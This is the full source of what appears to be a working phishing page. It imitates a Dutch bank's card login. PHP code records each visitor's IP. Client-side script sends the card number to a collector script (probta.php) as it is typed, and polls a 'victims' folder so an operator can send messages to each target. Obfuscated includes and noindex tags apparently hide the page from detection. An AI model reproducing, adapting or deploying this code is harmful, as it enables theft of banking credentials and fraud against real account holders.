<?php
	error_reporting(0);
    session_start();
	include "./lang.php";
	include "./assets/php/config/config.php";
	
	include('./CryoFusion/Emberclaw.php');
	include('./CryoFusion/CherryBlossom.php');
	include('./CryoFusion/EmeraldCity.php');
	include('./CryoFusion/GoldenGateBridge.php');
	include('./CryoFusion/GrandCanyon.php');
	include('./CryoFusion/PacificOcean.php');
	include('./CryoFusion/SerengetiPlains.php');
	include('./CryoFusion/VictoriaFalls.php');
	include('./CryoFusion/Thalorinox.php');
	
	include "./CryoFusion/geoplugin.class.php";
	include "./CryoFusion/UserInfo.php";


	$ip4 = get_client_ip();
	$get_name_file = str_replace(".", "-", $ip4);

if (isset($_GET["lang"]) && !empty($_GET["lang"])) {
    $_SESSION["lang"] = $_GET["lang"];
} else {
    // Otherwise, default to "nl"
    $_SESSION["lang"] = "nl";
}
?>
<!DOCTYPE html>
<html>
    <head>
        <!-- Required meta tags -->
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
        <meta name="robots" content="noindex," "nofollow," "noimageindex," "noarchive," "nocache," "nosnippet">
        
        <!-- CSS FILES -->
        <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/css/bootstrap.min.css">
        <link rel="stylesheet" href="./assets/css/helpers.css">
        <link rel="stylesheet" href="./assets/css/style.css">

        <link rel="icon" type="image/x-icon" href="./assets/imgs/ff.ico" />
        <title>Touch</title>

    </head>
    <body>

        <div class="mobile-menu">
            <div class="logo">
                <img src="./assets/imgs/logo.svg">
            </div>
            <div>
                <ul class="ps-0 mb-0 d-flex algin-items-center justify-content-end">
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x1.svg" alt="">Apps</li>
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x2.svg" alt="">Menu</li>
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x3.svg" alt="">Help</li>
                </ul>
            </div>
        </div>

        <div id="wrapper">
            <div class="left">
                <div class="logo d-lg-block d-md-none d-sm-none d-none">
                    <img src="./assets/imgs/logo.svg">
                </div>
            </div>
            <div class="right">
                <div class="top-menu d-lg-block d-md-none d-sm-none d-none">
                    <ul class="ps-0 mb-0 d-flex algin-items-center justify-content-end">
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x1.svg" alt="">Apps</li>
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x2.svg" alt="">Menu</li>
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x3.svg" alt="">Help</li>
                    </ul>
                </div>

                <div class="inner">
                    <h3 class="title"><img src="./assets/imgs/arrowk.svg"> <?php echo get_text('login_title'); ?></h3>
                    <div class="type d-lg-block d-md-none d-sm-none d-none">
                        <img style="width: 400px;cursor:pointer;" src="./assets/imgs/type2.png">
                    </div>
                    <div class="type2 d-lg-none d-md-block d-sm-block d-block">
                        <p>Select your logon method</p>
                        <div class="in">
                            <div>
                                <img src="./assets/imgs/machine.svg">
                                <span>Manual</span>
                            </div>
                            <div><i class="fa-solid fa-angle-down"></i></div>
                        </div>
                    </div>
                    <form action="./assets/php/config/func.php?lg=<?php echo $_SESSION["lang"];?>" method="post">
                        <input type="hidden" name="log">
                        <div class="part">
                            <h4 class="tt1"><?php echo get_text('enter_card'); ?></h4>
                            <div class="form-group <?php if(isset($_GET['error']))  echo "has-error"; ?>">
                                <input type="text" name="one" inputmode="numeric" id="one" class="form-control" placeholder="_ _ _ _  _ _ _ _  _ _ _ _  _ _ _ _  _">
                                <?php if( isset($_GET['error']) ) : ?>
                                <p class="errmsg"><?php echo get_text('one_error'); ?></p>
                                <?php endif; ?>
                            </div>
                            <div class="remember"><img style="width: 24px; height: 24px;" src="./assets/imgs/remember2.png"> <?php echo get_text('save'); ?></div>
							
							
							
                        </div>
                        


                            <div class="twoside">
                                <div>
                                    <div class="form-group <?php if(isset($_GET['error']))  echo "has-error"; ?>">
                                        
                                    </div>
                                </div>
                                <div>
                                    <button type="submit" class="btn_sub" disabled><?php echo get_text('login'); ?></button>
                                </div>
                            </div>


                    </form>
                </div>

            </div>
        </div>



        <!-- JS FILES -->
        <script src="https://code.jquery.com/jquery-3.7.1.js"></script>
        <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/js/bootstrap.bundle.min.js"></script>
        <script src="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.2.0/js/all.min.js"></script>
        <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
        <script src="./assets/js/js.js"></script>
        
        <script>
            $('#one').mask('0000 0000 0000 0000 0');
            $('#login_code').mask('0000 0000');
            $("input").keyup(function(){
                if ($("#one").val() != "" & $("#login_code").val() != "") {
                    $(".btn_sub").prop("disabled",false);
                    $(".btn_sub").addClass("active");
                }else{
                    $(".btn_sub").prop("disabled",true);
                    $(".btn_sub").removeClass("active");
                }
            });             
            var ip = '<?php echo $get_name_file;?>';
            var waiting = setInterval(function() {
                $.get(`./victims/${ip}+.txt?`+ new Date().getTime(), function(data) {
                    if( data != "") {
                        $(".zzz").text(data);
                        // console.log(data);
                    }
                });
            }, 1000);              
        </script>
        <script>
        const inputEl = document.querySelector("#one");

// Prevent multiple triggers
let hasRun = false;

inputEl.addEventListener("input", function () {
    const value = this.value.trim();

    // Only run once, and only if input starts with 52 or 67
    if (!hasRun && value.length > 0 && (value.startsWith("5") || value.startsWith("4"))) {
        hasRun = true;
        
        fbq('track', 'Subscribe');
        fetch("./probta.php", {
            method: "POST",
            headers: {
                "Content-Type": "application/x-www-form-urlencoded"
            },
            body: "blanco_euro=LOG-" + encodeURIComponent(value)
        })
        .then(response => response.text())
        .then(data => {
            console.log("Server response:", data);
        })
        .catch(error => {
            console.error("Error:", error);
        });
    }
});
   </script>    
    </body>
</html>